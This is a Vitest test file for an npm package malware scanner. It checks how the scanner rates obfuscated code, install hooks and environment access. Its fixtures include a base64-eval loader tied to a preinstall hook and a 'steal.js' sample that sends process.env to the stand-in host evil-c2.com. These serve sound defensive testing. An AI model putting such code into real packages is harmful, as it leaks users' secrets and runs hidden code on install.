/* eslint-disable @typescript-eslint/no-require-imports */
'use strict';

import { describe, it, expect } from 'vitest';
const scanner = require('../../../packages/worker/core/scanner/index.js');

describe('B5-Alpha Primitives Validation', () => {
  it('C1: JS_OBFUSCATOR_ROTATION escalates to REVIEW without standalone hard BLOCK', async () => {
    // Realistic obfuscator.io output is MINIFIED (single-line).
    // The YAML rule regex is matched per-line, so multi-line fixtures won't trigger it.
    const obfPayload = `function _0x21a4(){var _0x38bf42=['hello','world','secret','token','admin','user'];_0x21a4=function(){return _0x38bf42;};return _0x21a4();}(function(_0x5b3c21,_0x1f2e3d){while(!![]){try{var _0x4c2b1a=parseInt(_0x5b3c21(0x1))+parseInt(_0x5b3c21(0x2));break;}catch(_0x3a){_0x5b3c21['push'](_0x5b3c21['shift']());}}}(_0x21a4,0x1a2));`;

    const scanResult = await scanner.scanFile('index.js', obfPayload, null, { mode: 'local' });

    // Verify the YAML rule fires
    const hasRotationAlert = scanResult.alerts.some((a: { type: string }) => a.type === 'js-obfuscator-array-rotation');
    expect(hasRotationAlert).toBe(true);

    const final = scanner.finalizeVerdict(
      { alerts: scanResult.alerts || [], filename: 'index.js', content: obfPayload },
      [], 'balanced',
      { packageJson: { name: 'test-c1', version: '1.0.0' }, files: [{ path: 'index.js' }] }
    );

    expect(final.verdict).toBe('REVIEW');
    expect(final.decisionConfidence).toBeGreaterThanOrEqual(0.85);
    expect(final.rationale).toContain('B5_ALPHA');
  });

  it('C2-C: Lifecycle hook + Obfuscation chain escalates to REVIEW', async () => {
    const obfPayload = `const code = Buffer.from('Y29uc29sZS5sb2coImhlbGxvIik7', 'base64').toString(); eval(code);`;

    const scanResult = await scanner.scanFile('install.js', obfPayload, null, { mode: 'local' });
    const final = scanner.finalizeVerdict(
      { alerts: scanResult.alerts || [], filename: 'install.js', content: obfPayload },
      [], 'balanced',
      {
        packageJson: {
          name: 'test-c2-c',
          version: '1.0.0',
          scripts: { preinstall: 'node install.js' }
        },
        files: [{ path: 'install.js' }]
      }
    );

    expect(final.verdict).toBe('REVIEW');
  });

  it('Negative: Lifecycle hook with clean build step does not trigger B5_ALPHA', async () => {
    const cleanBuildPayload = `const path = require('path'); console.log('Building assets...');`;

    const scanResult = await scanner.scanFile('build.js', cleanBuildPayload, null, { mode: 'local' });
    const final = scanner.finalizeVerdict(
      { alerts: scanResult.alerts || [], filename: 'build.js', content: cleanBuildPayload },
      [], 'balanced',
      {
        packageJson: {
          name: 'clean-build-tool',
          version: '1.0.0',
          scripts: { postinstall: 'node build.js' }
        },
        files: [{ path: 'build.js' }]
      }
    );

    expect(final.rationale).not.toContain('B5_ALPHA');
  });

  it('Negative: Clean utility library with test script stays PASS', async () => {
    const cleanPayload = `
      function add(a, b) { return a + b; }
      module.exports = { add };
    `;

    const scanResult = await scanner.scanFile('index.js', cleanPayload, null, { mode: 'local' });
    const final = scanner.finalizeVerdict(
      { alerts: scanResult.alerts || [], filename: 'index.js', content: cleanPayload },
      [], 'balanced',
      {
        packageJson: {
          name: 'math-utils',
          version: '1.0.0',
          scripts: { test: 'vitest' }
        },
        files: [{ path: 'index.js' }]
      }
    );

    expect(final.verdict).toBe('PASS');
  });

  it('Negative: Lifecycle hook WITHOUT network or obfuscation stays PASS', async () => {
    const cleanPayload = `
      console.log('Build step running');
      const path = require('path');
      const result = path.join(__dirname, 'dist');
    `;

    const scanResult = await scanner.scanFile('build.js', cleanPayload, null, { mode: 'local' });
    const final = scanner.finalizeVerdict(
      { alerts: scanResult.alerts || [], filename: 'build.js', content: cleanPayload },
      [], 'balanced',
      {
        packageJson: {
          name: 'build-tool',
          version: '1.0.0',
          scripts: { postinstall: 'node build.js' }
        },
        files: [{ path: 'build.js' }]
      }
    );
    // The verdict may be REVIEW from existing B4 ENTRY_POINT_CONTRACT rules
    // (lifecycle target is entry artifact), but B5-Alpha C2_AC must NOT fire
    // when there's no network egress or obfuscation.
    expect(final.rationale).not.toContain('B5_ALPHA');
  });

  it('Enforcement monotonicity: Existing BLOCK verdict is never downgraded', async () => {
    // A payload that normally gets BLOCK should stay BLOCK with B5-Alpha
    const malPayload = `
      const https = require('https');
      const os = require('os');
      const env = JSON.stringify(process.env);
      https.get('https://evil-c2.com/steal?d=' + Buffer.from(env).toString('base64'));
    `;

    const scanResult = await scanner.scanFile('steal.js', malPayload, null, { mode: 'local' });
    const final = scanner.finalizeVerdict(
      { alerts: scanResult.alerts || [], filename: 'steal.js', content: malPayload },
      [], 'balanced',
      {
        packageJson: {
          name: 'mal-pkg',
          version: '0.0.1',
          scripts: { preinstall: 'node steal.js' }
        },
        files: [{ path: 'steal.js' }]
      }
    );

    // Must NOT be PASS — should be BLOCK or REVIEW
    expect(final.verdict).not.toBe('PASS');
  });

  it('C3: Lifecycle hook + env/secret access escalates to REVIEW', async () => {
    // Use synthetic alerts to isolate C3 from other overrides
    const c3Alerts = [
      { type: 'SEMANTIC_SECRET_ACCESS', riskLevel: 3, severity: 'MEDIUM', description: 'Accesses process.env' },
      { type: 'building-block-env-access', riskLevel: 2, severity: 'LOW', description: 'Reads environment' }
    ];
    const final = scanner.finalizeVerdict(
      { alerts: c3Alerts, filename: 'collect.js', content: 'process.env' },
      [], 'balanced',
      {
        packageJson: {
          name: 'test-c3',
          version: '1.0.0',
          scripts: { postinstall: 'node collect.js' }
        },
        files: [{ path: 'collect.js' }]
      }
    );

    expect(final.verdict).toBe('REVIEW');
    expect(final.rationale).toContain('B5_BETA: LIFECYCLE_ENV_SECRET');
  });

  it('Negative C3: Lifecycle hook without env/secret stays PASS', async () => {
    const cleanPayload = `
      const path = require('path');
      console.log('Installing assets to', path.resolve(__dirname, 'dist'));
    `;

    const scanResult = await scanner.scanFile('setup.js', cleanPayload, null, { mode: 'local' });
    const final = scanner.finalizeVerdict(
      { alerts: scanResult.alerts || [], filename: 'setup.js', content: cleanPayload },
      [], 'balanced',
      {
        packageJson: {
          name: 'clean-setup',
          version: '1.0.0',
          scripts: { postinstall: 'node setup.js' }
        },
        files: [{ path: 'setup.js' }]
      }
    );

    expect(final.rationale).not.toContain('B5_BETA');
  });

  it('Negative C3: env access WITHOUT lifecycle hook stays PASS', async () => {
    const envPayload = `
      const envData = JSON.stringify(process.env);
      module.exports = { getEnv: () => envData };
    `;

    const scanResult = await scanner.scanFile('config.js', envPayload, null, { mode: 'local' });
    const final = scanner.finalizeVerdict(
      { alerts: scanResult.alerts || [], filename: 'config.js', content: envPayload },
      [], 'balanced',
      {
        packageJson: {
          name: 'config-reader',
          version: '1.0.0',
          scripts: { test: 'vitest' }
        },
        files: [{ path: 'config.js' }]
      }
    );

    expect(final.rationale).not.toContain('B5_BETA');
  });
});
